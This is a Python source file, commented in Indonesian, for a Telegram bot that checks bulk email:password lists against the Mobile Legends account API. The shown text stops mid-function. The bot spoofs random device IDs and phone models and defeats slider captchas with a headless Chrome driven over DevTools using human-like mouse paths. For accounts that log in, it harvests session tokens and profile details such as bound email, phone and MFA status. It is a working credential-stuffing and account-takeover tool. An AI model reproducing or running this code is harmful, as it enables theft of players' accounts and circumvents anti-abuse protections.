#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# =====================================================================
#  MLBB DEVICE ID BOT  -  SATU FILE UTUH (copy-paste langsung jalan)
# =====================================================================
#  ALUR KERJA:
#     user kirim email:pass  (satu akun atau file .txt banyak akun)
#        -> bot login ke API account Moonton pakai Device ID
#        -> kalau captcha slider muncul, bot buka Chrome headless (CDP)
#           dan geser slider pakai kurva ease-out
#        -> kalau akun VALID  -> bot kirim Device ID + token + profil
#        -> kalau V2L / LOCKED / INVALID -> bot kirim alasannya
#
#  FITUR:
#    1) Cek 1 akun lewat chat     : kirim teks "email:pass"
#    2) Cek banyak akun           : kirim file .txt (bot download sendiri)
#    3) Device ID                 : acak per akun, atau kamu tentukan sendiri
#                                   (/setdev)  atau tempel di pesan
#    4) Cek format Device ID       : /dev and_xxxx
#    5) Database SQLite + export  : /hasil /valid /stats
#    6) Resume                     : akun yang sudah dicek dicatat ke done.txt
#
#  INSTALL:
#      pip install requests websocket-client
#      Termux: pkg update && pkg install python chromium
#
#  JALAN:
#      python3 mlbb_deviceid_bot.py
#
#  CATATAN PENTING:
#    Semua endpoint & nama field API ada di blok CONFIG paling atas.
#    Kalau Moonton mengganti path / parameter / kode response, cukup edit
#    di situ. Bagian lain script tidak perlu disentuh.
# =====================================================================

import os
import re
import sys
import json
import math
import time
import random
import shutil
import sqlite3
import string
import subprocess
import threading
import traceback
from datetime import datetime

try:
    import requests
except ImportError:
    sys.exit("Modul 'requests' belum ada. Jalankan: pip install requests")

try:
    import websocket  # websocket-client, dipakai untuk CDP (bukan Playwright)
except Exception:
    websocket = None


# =====================================================================
# ============================  CONFIG  ==============================
# =====================================================================

# ----------------------- Telegram -----------------------------------
BOT_TOKEN = "ISI_TOKEN_BOT_DARI_BOTFATHER"
ADMIN_IDS = [123456789]          # contoh: [111, 222]
ALLOW_ALL_USERS = False          # True = siapa saja boleh pakai bot
MAX_PARALLEL_JOBS = 1            # 1 job batch sekaligus (biar tidak kena limit)

# ----------------------- API Moonton --------------------------------
API_BASE        = "https://api-accountmt.mobilelegends.com"
LOGIN_PATH      = "/api/v1/user/login"
PING_PATH       = "/api/v1/user/ping"
PROFILE_PATHS   = [
    "/api/v1/user/info",
    "/api/v1/user/profile",
    "/api/v2/user/profile",
    "/api/v1/user/detail",
]
HERO_PATHS      = [
    "/api/v1/hero/list",
    "/api/v1/user/hero",
    "/api/v1/user/heroes",
]

# Halaman captcha slider. Kosongkan ("") kalau captcha muncul langsung
# di response login - script akan tetap coba pakai halaman login.
CAPTCHA_PATH    = "/captcha"

# ----------------------- Device ID ----------------------------------
# "moonton" -> and_<56 hex>-<xxxx-xxxx-xxxx>-<12 hex>   (format MLBB)
# "hex32"   -> 32 karakter hex (format device_id internal)
DEVICE_ID_STYLE = "moonton"

# Kalau diisi, SEMUA login pakai device id ini (bisa ditimpa per user
# lewat /setdev atau dengan menempel device id di pesan).
FIXED_DEVICE_ID = ""             # contoh: "and_f28d6146....-8868-...."

# Device model yang dipakai sebagai identitas request
DEVICE_MODELS = [
    "SM-G950F", "SM-A505F", "SM-A125F", "Redmi Note 8", "Redmi Note 10",
    "RMX2185", "Infinix X688B", "vivo 1904", "CPH2083", "M2007J20CG",
    "Pixel 4a", "Redmi 9C", "SM-A022F",
]
OS_VERSIONS = ["8.0.0", "9", "10", "11", "12", "13"]

# ----------------------- Timing -------------------------------------
DELAY_MIN     = 4.0              # jeda minimum antar akun (detik)
DELAY_MAX     = 8.0              # jeda maksimum antar akun (detik)
HTTP_TIMEOUT  = 30
RETRY_NETWORK = 2                # ulang kalau error jaringan (bukan captcha)
PROGRESS_EVERY = 5               # update pesan progres tiap N akun

# ----------------------- Browser (CDP) ------------------------------
CHROME_PORT   = 9222
CHROME_BIN    = ""               # kosong = auto-detect (chromium di Termux)
HEADLESS      = True
CDP_TIMEOUT   = 45
CAPTCHA_TRIES = 4

# ----------------------- Kode response ------------------------------
CODE_OK       = 0
CODE_V2L      = 1086
CODE_LOCKED   = (1004, 1005)

# ----------------------- Status yang dianggap sukses login ----------
# "valid" dan "v2l" sama-sama berarti email+password benar.
SUCCESS_STATUS = ("valid", "v2l")


# =====================================================================
# ===========================  DIREKTORI  ============================
# =====================================================================

BASE_DIR   = os.path.dirname(os.path.abspath(__file__))
DATA_DIR   = os.path.join(BASE_DIR, "data")
UPLOAD_DIR = os.path.join(DATA_DIR, "uploads")
OUT_DIR    = os.path.join(BASE_DIR, "out")
DB_PATH    = os.path.join(DATA_DIR, "bot.db")
DONE_PATH  = os.path.join(DATA_DIR, "done.txt")
LOG_PATH   = os.path.join(DATA_DIR, "bot.log")

for _d in (DATA_DIR, UPLOAD_DIR, OUT_DIR):
    os.makedirs(_d, exist_ok=True)


# =====================================================================
# ============================  UTIL  ================================
# =====================================================================

def now():
    return datetime.now().strftime("%Y-%m-%d %H:%M:%S")


def log(*args):
    msg = "[%s] %s" % (now(), " ".join(str(a) for a in args))
    try:
        print(msg, flush=True)
    except Exception:
        pass
    try:
        with open(LOG_PATH, "a", encoding="utf-8") as f:
            f.write(msg + "\n")
    except Exception:
        pass


def hexs(n):
    return "".join(random.choice("0123456789abcdef") for _ in range(n))


def gen_device_id(style=None):
    """Bikin device id sesuai format yang dipilih di CONFIG."""
    style = style or DEVICE_ID_STYLE
    if style == "hex32":
        return hexs(32)
    # format MLBB: and_<56 hex>-<uuid pendek>
    return "and_%s-%s-%s-%s-%s" % (
        hexs(56),
        hexs(4), hexs(4), hexs(4), hexs(12),
    )


_RE_DEVICE = re.compile(r"(and_[0-9a-fA-F]{20,}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-"
                        r"[0-9a-fA-F]{4}-[0-9a-fA-F]{6,}|[0-9a-fA-F]{32,64})")


def find_device_in_text(text):
    m = _RE_DEVICE.search(text or "")
    return m.group(1) if m else None


def device_report(dev):
    """Analisa format device id - dipakai perintah /dev."""
    d = (dev or "").strip()
    info = {
        "id": d,
        "len": len(d),
        "prefix_and": d.startswith("and_"),
        "hex_only": bool(re.fullmatch(r"[0-9a-fA-F]+", d.replace("and_", "").replace("-", ""))),
        "shape": "unknown",
        "ok": False,
        "note": "",
    }
    if re.fullmatch(r"[0-9a-fA-F]{32}", d):
        info.update(shape="hex32 (internal device_id)", ok=True,
                    note="Format 32 hex - dipakai sebagai device_id login.")
    elif re.fullmatch(r"and_[0-9a-fA-F]{40,64}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-"
                      r"[0-9a-fA-F]{4}-[0-9a-fA-F]{6,}", d):
        info.update(shape="moonton (and_...-uuid)", ok=True,
                    note="Format device fingerprint MLBB: prefix and_, hash hex, ekor UUID.")
    elif d.startswith("and_"):
        info.update(shape="and_ tapi panjang/struktur tidak standar",
                    note="Cek lagi jumlah hex dan ekor UUID-nya.")
    else:
        info.update(shape="tidak dikenali", note="Bukan and_... dan bukan 32 hex.")

    # info tambahan
    body = d.replace("and_", "")
    info["hex_count"] = len(re.sub(r"[^0-9a-fA-F]", "", body))
    info["uuid_tail"] = d.split("-")[-1] if "-" in d else "-"
    return info


def mask_token(tok):
    if not tok:
        return "-"
    t = str(tok)
    if len(t) <= 12:
        return t
    return t[:8] + "..." + t[-4:]


def human_size(n):
    for unit in ("B", "KB", "MB", "GB"):
        if n < 1024 or unit == "GB":
            return ("%d B" % n) if unit == "B" else ("%.1f %s" % (n, unit))
        n /= 1024.0
    return str(n)


def gen_model():
    return random.choice(DEVICE_MODELS)


def gen_osver():
    return random.choice(OS_VERSIONS)


# =====================================================================
# ==============================  DB  ================================
# =====================================================================

_db_lock = threading.Lock()


def db():
    conn = sqlite3.connect(DB_PATH, timeout=30)
    conn.row_factory = sqlite3.Row
    return conn


def init_db():
    conn = db()
    try:
        conn.executescript("""
        CREATE TABLE IF NOT EXISTS results (
            id          INTEGER PRIMARY KEY AUTOINCREMENT,
            email       TEXT,
            password    TEXT,
            status      TEXT,
            code        TEXT,
            msg         TEXT,
            device_id   TEXT,
            token       TEXT,
            nickname    TEXT,
            level       TEXT,
            server_id   TEXT,
            country     TEXT,
            created_at  TEXT,
            last_login  TEXT,
            profile     TEXT,
            ts          TEXT
        );
        CREATE INDEX IF NOT EXISTS idx_email ON results(email);
        CREATE INDEX IF NOT EXISTS idx_status ON results(status);

        CREATE TABLE IF NOT EXISTS settings (
            key   TEXT PRIMARY KEY,
            value TEXT
        );

        CREATE TABLE IF NOT EXISTS stats (
            key   TEXT PRIMARY KEY,
            value TEXT
        );
        """)
        conn.commit()
    finally:
        conn.close()


def q(sql, args=()):
    with _db_lock:
        conn = db()
        try:
            cur = conn.execute(sql, args)
            return [dict(r) for r in cur.fetchall()]
        finally:
            conn.close()


def ex(sql, args=()):
    with _db_lock:
        conn = db()
        try:
            cur = conn.execute(sql, args)
            conn.commit()
            return cur.lastrowid
        finally:
            conn.close()


def get_setting(key, default=None):
    rows = q("SELECT value FROM settings WHERE key=?", (key,))
    return rows[0]["value"] if rows else default


def set_setting(key, value):
    if value is None:
        ex("DELETE FROM settings WHERE key=?", (key,))
    else:
        ex("INSERT INTO settings(key,value) VALUES(?,?) "
           "ON CONFLICT(key) DO UPDATE SET value=excluded.value", (key, str(value)))


def bump_stat(key, delta=1):
    rows = q("SELECT value FROM stats WHERE key=?", (key,))
    val = int(rows[0]["value"]) if rows else 0
    val += delta
    ex("INSERT INTO stats(key,value) VALUES(?,?) "
       "ON CONFLICT(key) DO UPDATE SET value=excluded.value", (key, str(val)))
    return val


def save_result(r):
    """Timpa baris lama dengan email yang sama, simpan yang terbaru."""
    profile = r.get("profile") or {}
    ex("DELETE FROM results WHERE email=?", (r.get("email"),))
    ex("""INSERT INTO results
          (email,password,status,code,msg,device_id,token,nickname,level,
           server_id,country,created_at,last_login,profile,ts)
          VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)""",
       (
           r.get("email"), r.get("password"), r.get("status"), str(r.get("code")),
           r.get("msg"), r.get("device_id"), r.get("token"),
           profile.get("nickname", "-"), profile.get("level", "-"),
           profile.get("server_id", "-"), profile.get("country", "-"),
           profile.get("created_at", "-"), profile.get("last_login", "-"),
           json.dumps(r.get("profile") or {}, ensure_ascii=False),
           now(),
       ))
    bump_stat("checked")


# ------------------------- resume (done.txt) ------------------------

_done_lock = threading.Lock()


def load_done():
    s = set()
    try:
        with open(DONE_PATH, "r", encoding="utf-8") as f:
            for line in f:
                line = line.strip().lower()
                if line:
                    s.add(line)
    except Exception:
        pass
    return s


def append_done(email):
    with _done_lock:
        try:
            with open(DONE_PATH, "a", encoding="utf-8") as f:
                f.write(email.strip().lower() + "\n")
        except Exception as e:
            log("append_done error", e)


# =====================================================================
# ==============================  PARSER  ============================
# =====================================================================

# BOM, zero-width, NBSP, soft hyphen, dll dibuang
_JUNK = dict.fromkeys(map(ord, "\ufeff\u200b\u200c\u200d\u2060\u180e\u00ad\u00a0\u2000\u2001"), None)

_RE_EMAIL = re.compile(r"[A-Za-z0-9._%+\-]+@[A-Za-z0-9.\-]+\.[A-Za-z]{2,}")
_RE_PAIR = re.compile(
    r"([A-Za-z0-9._%+\-]+@[A-Za-z0-9.\-]+\.[A-Za-z]{2,})\s*[:|;,\t ]\s*([^\s:|,;]{3,64})")
_RE_LBL_MAIL = re.compile(r"(?i)^(?:[#\-\*\s]*)?(?:email|e-mail|mail|user|username|login)\s*[:=]\s*(\S+@\S+)")
_RE_LBL_PASS = re.compile(r"(?i)^(?:[#\-\*\s]*)?(?:pass|password|pw|sandi)\s*[:=]\s*(\S{3,64})")
_RE_LEAD_NO = re.compile(r"^\s*\d{1,5}[.):]?\s*$")


def _push(out, seen, email, password):
    email = (email or "").strip().strip("|,;:").lower()
    password = (password or "").strip().strip("|,;:'\" ")
    if not email or not password:
        return
    if "@" not in email or "." not in email.split("@")[-1]:
        return
    if email in seen:
        return
    # buang password yang jelas bukan password (misal metadata baris berikutnya)
    if len(password) < 3 or password.lower() in ("none", "null", "-", "n/a"):
        return
    seen.add(email)
    out.append({"email": email, "password": password})


def parse_upass(raw_text):
    """
    Read dua format sekaligus:
      a) email:pass  /  email|pass  /  3| email | pass
      b) format blok checker:
             1
             email: xxx@yyy.com
             password: zzz
             ...
    """
    text = (raw_text or "").translate(_JUNK)
    text = text.replace("\r\n", "\n").replace("\r", "\n")
    out = []
    seen = set()

    # ---- format blok (label) ----
    pending_mail = None
    for line in text.splitlines():
        s = line.strip()
        if not s:
            continue
        m = _RE_LBL_MAIL.search(s)
        if m:
            pending_mail = m.group(1)
        p = _RE_LBL_PASS.search(s)
        if p and pending_mail:
            _push(out, seen, pending_mail, p.group(1))
            pending_mail = None

    # ---- format pasangan (email:pass) ----
    for m in _RE_PAIR.finditer(text):
        _push(out, seen, m.group(1), m.group(2))

    return out


def parse_single(raw_text):
    """Ambil satu pasangan pertama dari pesan bebas."""
    accs = parse_upass(raw_text)
    return accs[0] if accs else None


# =====================================================================
# =========================  CAPTCHA (CDP)  ==========================
#  Tanpa Playwright / Selenium. Chrome headless + Chrome DevTools
#  Protocol lewat websocket-client. Cocok buat Termux.
# =====================================================================

FIND_SLIDER_JS = r"""
(function(){
  function rct(el){var r=el.getBoundingClientRect();
    return {x:r.x,y:r.y,w:r.width,h:r.height};}
  var out={sliders:[],tracks:[],text:(document.body?document.body.innerText:'').slice(0,800)};
  var sel=['#nc_1_n1z','.nc_iconfont.btn_slide','.slider-btn','.sliderBtn','#slider',
           '.btn_slide','.verify-slider','.slider','[class*=slider]','[class*=Slider]',
           '[class*=drag]','[class*=Drag]'];
  var pushed={};
  sel.forEach(function(s){
    try{
      document.querySelectorAll(s).forEach(function(el){
        var r=rct(el);
        if(r.w>10&&r.h>10&&r.w<700&&!pushed[s+r.x+'_'+r.y]){
          pushed[s+r.x+'_'+r.y]=1;
          out.sliders.push({sel:s,x:r.x,y:r.y,w:r.w,h:r.h});
        }
      });
    }catch(e){}
  });
  try{
    document.querySelectorAll('[class*=track],[class*=Track]').forEach(function(el){
      var r=rct(el);
      if(r.w>50&&r.h>10)out.tracks.push({x:r.x,y:r.y,w:r.width,h:r.height});
    });
  }catch(e){}
  return JSON.stringify(out);
})()
"""

GRAB_STATE_JS = r"""
(function(){
  var o={ls:{},ss:{},cookie:'',href:'',text:''};
  try{for(var i=0;i<localStorage.length;i++){var k=localStorage.key(i);
      o.ls[k]=String(localStorage.getItem(k)).slice(0,2000);}}catch(e){}
  try{for(var i=0;i<sessionStorage.length;i++){var k=sessionStorage.key(i);
      o.ss[k]=String(sessionStorage.getItem(k)).slice(0,2000);}}catch(e){}
  try{o.cookie=document.cookie||'';}catch(e){}
  try{o.href=location.href||'';}catch(e){}
  try{o.text=(document.body?document.body.innerText:'').slice(0,3000);}catch(e){}
  return JSON.stringify(o);
})()
"""


class CDP(object):
    """Klien Chrome DevTools Protocol minimal."""

    def __init__(self, port=CHROME_PORT, binary=CHROME_BIN):
        self.port = port
        self.binary = binary
        self.proc = None
        self.ws = None
        self.ws_url = None
        self.mid = 0
        self.lock = threading.Lock()
        self.profile_dir = os.path.join(DATA_DIR, ".chrome-profile")

    def find_binary(self):
        if self.binary:
            p = shutil.which(self.binary) or self.binary
            if p and os.path.exists(p):
                return p
        for c in ("chromium", "chromium-browser", "google-chrome",
                  "google-chrome-stable", "chrome"):
            p = shutil.which(c)
            if p:
                return p
        for p in (
            "/data/data/com.termux/files/usr/bin/chromium-browser",
            "/data/data/com.termux/files/usr/bin/chromium",
            "/usr/bin/chromium", "/usr/bin/chromium-browser",
            "/usr/bin/google-chrome",
        ):
            if os.path.exists(p):
                return p
        return None

    def start(self):
        bin_path = self.find_binary()
        if not bin_path:
            log("chrome tidak ditemukan - captcha tidak bisa dilewati otomatis")
            return False
        args = [
            bin_path,
            "--headless=new" if HEADLESS else "--start-maximized",
            "--no-sandbox",
            "--disable-gpu",
            "--disable-dev-shm-usage",
            "--disable-notifications",
            "--no-first-run",
            "--no-default-browser-check",
            "--window-size=480,900",
            "--remote-debugging-port=%d" % self.port,
            "--user-data-dir=%s" % self.profile_dir,
            "about:blank",
        ]
        try:
            self.proc = subprocess.Popen(
                args, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                stdin=subprocess.DEVNULL)
        except Exception as e:
            log("gagal start chrome:", e)
            return False

        for _ in range(60):
            try:
                r = requests.get("http://127.0.0.1:%d/json/version" % self.port, timeout=1)
                if r.status_code == 200:
                    self.ws_url = r.json().get("webSocketDebuggerUrl")
                    if self.ws_url:
                        return True
            except Exception:
                pass
            time.sleep(0.5)
        log("chrome tidak membuka port debug")
        return False

    def connect(self):
        if websocket is None:
            raise RuntimeError("websocket-client belum ada: pip install websocket-client")
        if not self.ws_url:
            raise RuntimeError("ws_url kosong")
        if self.ws:
            try:
                self.ws.close()
            except Exception:
                pass
        self.ws = websocket.create_connection(self.ws_url, timeout=CDP_TIMEOUT)
        return True

    def stop(self):
        try:
            if self.ws:
                self.ws.close()
        except Exception:
            pass
        self.ws = None
        if self.proc:
            try:
                self.proc.terminate()
                self.proc.wait(timeout=8)
            except Exception:
                try:
                    self.proc.kill()
                except Exception:
                    pass
        self.proc = None

    def send(self, method, params=None, session=None):
        with self.lock:
            self.mid += 1
            mid = self.mid
            msg = {"id": mid, "method": method, "params": params or {}}
            if session:
                msg["sessionId"] = session
            self.ws.send(json.dumps(msg))

        deadline = time.time() + CDP_TIMEOUT
        while time.time() < deadline:
            try:
                raw = self.ws.recv()
            except Exception:
                return {}
            if not raw:
                continue
            try:
                data = json.loads(raw)
            except Exception:
                continue
            if data.get("id") == mid:
                if "error" in data:
                    log("cdp error", method, data.get("error"))
                return data
        return {}

    def js(self, sid, expr):
        r = self.send("Runtime.evaluate",
                      {"expression": expr, "returnByValue": True,
                       "awaitPromise": False}, sid)
        try:
            return r["result"]["result"].get("value")
        except Exception:
            return None

    def new_page(self, url):
        r = self.send("Target.createTarget", {"url": "about:blank"})
        tid = (r.get("result") or {}).get("targetId")
        if not tid:
            raise RuntimeError("createTarget gagal")
        r = self.send("Target.attachToTarget", {"targetId": tid, "flatten": True})
        sid = (r.get("result") or {}).get("sessionId")
        if not sid:
            raise RuntimeError("attachToTarget gagal")
        self.send("Page.enable", {}, sid)
        self.send("Runtime.enable", {}, sid)
        self.send("Page.navigate", {"url": url}, sid)
        time.sleep(2.5)
        return sid

    def mouse(self, sid, etype, x, y, button="left", buttons=1):
        self.send("Input.dispatchMouseEvent", {
            "type": etype, "x": float(x), "y": float(y),
            "button": button, "buttons": buttons, "clickCount": 1,
        }, sid)


class SliderSolver(object):
    """Geser slider captcha pakai kurva ease-out + jitter sampai token keluar."""

    def __init__(self):
        self.cdp = CDP()

    def _drag(self, sid, sx, sy, dist):
        self.cdp.mouse(sid, "mousePressed", sx, sy)
        time.sleep(random.uniform(0.10, 0.22))

        steps = random.randint(26, 40)
        for i in range(1, steps + 1):
            t = i / float(steps)
            ease = 1.0 - math.pow(1.0 - t, 3.0)          # ease-out cubic
            x = sx + dist * ease
            y = sy + math.sin(t * math.pi) * random.uniform(-1.6, 1.6)
            self.cdp.mouse(sid, "mouseMoved", x, y)
            time.sleep(random.uniform(0.012, 0.032))

        # overshoot kecil lalu balik - gerakan manusia
        ov = random.uniform(2, 6)
        self.cdp.mouse(sid, "mouseMoved", sx + dist + ov, sy)
        time.sleep(random.uniform(0.05, 0.12))
        self.cdp.mouse(sid, "mouseMoved", sx + dist, sy)
        time.sleep(random.uniform(0.08, 0.18))
        self.cdp.mouse(sid, "mouseReleased", sx + dist, sy)

    @staticmethod
    def _find_token(state):
        if not isinstance(state, dict):
            return None
        keys = ("token", "captcha_token", "captchatoken", "session", "access_token")
        pools = []
        for sec in ("ls", "ss"):
            if isinstance(state.get(sec), dict):
                pools.append(state[sec])
        for pool in pools:
            for k, v in pool.items():
                lk = str(k).lower()
                if any(x in lk for x in keys) and v and len(str(v)) >= 8:
                    return str(v)
        blob = "%s %s %s" % (state.get("cookie", ""), state.get("text", ""),
                             state.get("href", ""))
        m = re.search(r"(?:token|captcha)[\"'\s:=]+([A-Za-z0-9._\-]{16,})", blob, re.I)
        if m:
            return m.group(1)
        return None

    def solve(self, url, attempts=CAPTCHA_TRIES):
        if websocket is None:
            log("slider: websocket-client tidak ada")
            return None
        if not self.cdp.start():
            return None
        try:
            self.cdp.connect()
        except Exception as e:
            log("slider connect error", e)
            self.cdp.stop()
            return None

        try:
            sid = self.cdp.new_page(url)
            for _ in range(attempts):
                time.sleep(random.uniform(1.5, 2.8))
                try:
                    state = json.loads(self.cdp.js(sid, GRAB_STATE_JS) or "{}")
                except Exception:
                    state = {}
                token = self._find_token(state)
                if token:
                    log("slider: token dapat")
                    return token

                try:
                    info = json.loads(self.cdp.js(sid, FIND_SLIDER_JS) or "{}")
                except Exception:
                    info = {}

                sliders = info.get("sliders") or []
                tracks = info.get("tracks") or []
                if not sliders:
                    self.cdp.send("Page.reload", {}, sid)
                    time.sleep(2.0)
                    continue

                s = sliders[0]
                sx = s["x"] + s["w"] / 2.0
                sy = s["y"] + s["h"] / 2.0
                if tracks:
                    tr = tracks[0]
                    dist = max(60.0, tr["w"] - s["w"] * 0.5)
                else:
                    dist = random.uniform(240, 320)

                self._drag(sid, sx, sy, dist)
                time.sleep(random.uniform(1.2, 2.0))

            try:
                state = json.loads(self.cdp.js(sid, GRAB_STATE_JS) or "{}")
            except Exception:
                state = {}
            return self._find_token(state)
        except Exception as e:
            log("slider error", e)
            return None
        finally:
            self.cdp.stop()


_solver = None
_solver_lock = threading.Lock()


def get_solver():
    global _solver
    with _solver_lock:
        if _solver is None:
            _solver = SliderSolver()
        return _solver


def solve_captcha(email, device_id):
    base = API_BASE.rstrip("/") + (CAPTCHA_PATH or "")
    qs = "?email=%s&device_id=%s&ts=%d" % (
        requests.utils.quote(email, safe=""), device_id,
        int(time.time() * 1000))
    return get_solver().solve(base + qs)


# =====================================================================
# ============================  ML API  ==============================
# =====================================================================

UA = "okhttp/4.9.3"


def _headers(token=None):
    h = {
        "User-Agent": UA,
        "Accept": "application/json",
        "Content-Type": "application/json; charset=utf-8",
        "Accept-Language": "en-US,en;q=0.9",
        "Connection": "keep-alive",
    }
    if token:
        h["Authorization"] = "Bearer %s" % token
        h["token"] = str(token)
    return h


def ml_login(email, password, device_id=None, captcha_token=None):
    url = API_BASE.rstrip("/") + LOGIN_PATH
    dev = device_id or gen_device_id()
    model = gen_model()
    osver = gen_osver()

    payload = {
        "email": email,
        "password": password,
        "device_id": dev,
        "deviceId": dev,
        "device_model": model,
        "device_brand": model.split()[0],
        "os": "android",
        "os_version": osver,
        "app_id": 10001,
        "login_type": 0,
        "channel": "and_googleplay",
        "lang": "en",
        "sdk_ver": "1.0.0",
        "ts": int(time.time()),
    }
    if captcha_token:
        payload["captcha_token"] = captcha_token
        payload["captcha"] = captcha_token

    try:
        r = requests.post(url, json=payload, headers=_headers(),
                          timeout=HTTP_TIMEOUT)
    except Exception as e:
        return {"code": -1, "msg": "network: %s" % e, "data": {},
                "token": None, "device_id": dev}

    body = r.text or ""
    ctype = (r.headers.get("Content-Type") or "").lower()
    looks_html = ("html" in ctype) or body.lstrip().lower().startswith("<")
    if looks_html or (body.strip()[:1] != "{"):
        return {"code": -999, "captcha": True, "msg": "captcha/html", "data": {},
                "token": None, "device_id": dev, "raw": body[:400]}

    try:
        j = r.json()
    except Exception:
        return {"code": -999, "captcha": True, "msg": "bukan json", "data": {},
                "token": None, "device_id": dev, "raw": body[:400]}

    if not isinstance(j, dict):
        return {"code": -1, "msg": "respons aneh", "data": {},
                "token": None, "device_id": dev}

    code = j.get("code", j.get("ret", j.get("status")))
    try:
        code = int(code)
    except Exception:
        code = -1

    data = j.get("data") if isinstance(j.get("data"), dict) else {}

    token = None
    for k in ("token", "session_token", "access_token", "auth_token"):
        if data.get(k):
            token = data[k]
            break
    if not token:
        for holder in (data.get("user_info"), data.get("user"), data.get("account")):
            if isinstance(holder, dict):
                for k in ("token", "session_token", "access_token"):
                    if holder.get(k):
                        token = holder[k]
                        break
            if token:
                break
    if not token:
        for k in ("token", "session_token"):
            if j.get(k):
                token = j[k]
                break

    # device id yang dilaporkan server (kalau ada) - dipakai kalau berbeda
    dev_from_server = None
    for holder in (data, data.get("user_info") or {}, data.get("device") or {}):
        if isinstance(holder, dict):
            for k in ("device_id", "deviceId", "device_no", "deviceid"):
                if holder.get(k):
                    dev_from_server = str(holder[k])
                    break
        if dev_from_server:
            break

    return {
        "code": code,
        "msg": str(j.get("msg") or j.get("message") or j.get("error") or ""),
        "data": data,
        "token": token,
        "device_id": dev,
        "device_id_server": dev_from_server,
        "raw": j,
    }


def classify(res):
    if res.get("captcha"):
        return "captcha"
    code = res.get("code")
    if code == CODE_OK:
        return "valid"
    if code == CODE_V2L:
        return "v2l"                 # email+pass benar, akun belum terverifikasi
    if code in CODE_LOCKED:
        return "locked"              # terkunci di device lain
    return "invalid"


def ml_profile(token, device_id):
    headers = _headers(token)
    params = {"token": token, "device_id": device_id}
    for p in PROFILE_PATHS:
        try:
            r = requests.get(API_BASE.rstrip("/") + p, headers=headers,
                             params=params, timeout=HTTP_TIMEOUT)
            if r.status_code != 200:
                continue
            j = r.json()
        except Exception:
            continue
        d = j.get("data") if isinstance(j, dict) else None
        if isinstance(d, dict) and d:
            return d
    return {}


def ml_heroes(token, device_id):
    headers = _headers(token)
    params = {"token": token, "device_id": device_id}
    for p in HERO_PATHS:
        try:
            r = requests.get(API_BASE.rstrip("/") + p, headers=headers,
                             params=params, timeout=HTTP_TIMEOUT)
            if r.status_code != 200:
                continue
            j = r.json()
        except Exception:
            continue
        d = j.get("data") if isinstance(j, dict) else None
        if isinstance(d, list):
            return d
        if isinstance(d, dict):
            for k in ("list", "heroes", "hero_list", "items"):
                if isinstance(d.get(k), list):
                    return d[k]
    return []


def pick(d, *paths):
    for p in paths:
        cur, ok = d, True
        for part in p.split("."):
            if isinstance(cur, dict) and part in cur:
                cur = cur[part]
            elif isinstance(cur, list) and part.isdigit() and int(part) < len(cur):
                cur = cur[int(part)]
            else:
                ok = False
                break
        if ok and cur not in (None, "", [], {}):
            return cur
    return None


def _g(d, *paths, **kw):
    v = pick(d, *paths)
    return kw.get("default", "-") if v is None else v


def enrich(email, token, device_id):
    """Ambil profil lengkap. Tidak pernah raise - field kosong jadi '-'."""
    prof, heroes = {}, []
    try:
        prof = ml_profile(token, device_id)
    except Exception as e:
        log("enrich profile error", email, e)
    try:
        heroes = ml_heroes(token, device_id)
    except Exception as e:
        log("enrich heroes error", email, e)

    out = {
        "nickname": _g(prof, "nickname", "nick_name", "name", "userInfo.nickname", "ign"),
        "level": _g(prof, "level", "user_level", "userInfo.level", "base.level"),
        "exp": _g(prof, "exp", "experience", "userInfo.exp"),
        "rank_point": _g(prof, "rank_point", "rankpoint", "rank.point", "rank.score"),
        "tier": _g(prof, "tier", "rank_name", "rank.name", "rank.tier", "tier_name"),
        "server_id": _g(prof, "server_id", "serverid", "zone_id", "server"),
        "country": _g(prof, "country", "region", "country_code", "zone"),
        "created_at": _g(prof, "created_at", "createtime", "create_time", "reg_time"),
        "last_login": _g(prof, "last_login", "lastlogin", "last_login_time", "login_time"),
        "hero_count": _g(prof, "hero_count", "heroes", "total_hero"),
        "skin_count": _g(prof, "skin_count", "skins", "total_skin"),
        "collector_points": _g(prof, "collector_points", "collector", "collection_point"),
        "bind_email": _g(prof, "bind_email", "email", "binds.email"),
        "bind_phone": _g(prof, "bind_phone", "phone", "mobile", "binds.phone"),
        "mfa": _g(prof, "mfa", "two_factor", "mfa_status", "google_auth"),
        "raw_ok": bool(prof),
    }

    top = []
    try:
        norm = []
        for h in (heroes or []):
            if not isinstance(h, dict):
                continue
            name = pick(h, "hero_name", "name", "heroName", "nickname")
            power = pick(h, "power", "hero_power", "score", "rank_power")
            if name:
                try:
                    pv = int(power)
                except Exception:
                    pv = 0
                norm.append((pv, str(name)))
        norm.sort(reverse=True)
        top = [{"hero": n, "power": p} for p, n in norm[:5]]
    except Exception as e:
        log("enrich hero error", e)

    out["top5_heroes"] = top or [{"hero": "-", "power": "-"}]
    return out


# =====================================================================
# ==========================  CHECKER CORE  ==========================
# =====================================================================

def check_one(email, password, device_id=None):
    """
    Login satu akun, kembalikan dict hasil.
    device_id = None -> pakai FIXED_DEVICE_ID atau generate baru.
    """
    dev = device_id or FIXED_DEVICE_ID or gen_device_id()

    res = None
    for attempt in range(RETRY_NETWORK + 1):
        res = ml_login(email, password, dev)
        if res.get("code") != -1:
            break
        time.sleep(2 + attempt * 2)

    status = classify(res)

    # captcha -> solve lalu login ulang
    if status == "captcha":
        log("captcha muncul:", email)
        token_cap = solve_captcha(email, dev)
        if token_cap:
            res = ml_login(email, password, dev, captcha_token=token_cap)
            status = classify(res)
        if status == "captcha":
            # masih captcha walau sudah dicoba -> anggap butuh captcha manual
            status = "captcha"

    out = {
        "email": email,
        "password": password,
        "status": status,
        "code": res.get("code"),
        "msg": res.get("msg") or "",
        "device_id": res.get("device_id") or dev,
        "device_id_server": res.get("device_id_server"),
        "token": res.get("token"),
        "profile": None,
    }

    # akun valid -> tarik profil (butuh token; v2l biasanya belum ada token)
    if status in SUCCESS_STATUS and out["token"]:
        try:
            out["profile"] = enrich(email, out["token"], out["device_id"])
        except Exception as e:
            log("enrich gagal:", email, e)
            out["profile"] = {"raw_ok": False}

    # device id final: kalau server balikin device id sendiri, itu yang utama
    if out.get("device_id_server"):
        out["display_device_id"] = out["device_id_server"]
    else:
        out["display_device_id"] = out["device_id"]

    return out


def fmt_one(r):
    """Format hasil satu akun jadi teks Telegram."""
    st = r.get("status")
    head = {
        "valid":   "✅ VALID",
        "v2l":     "🟡 VALID (V2L / belum verifikasi)",
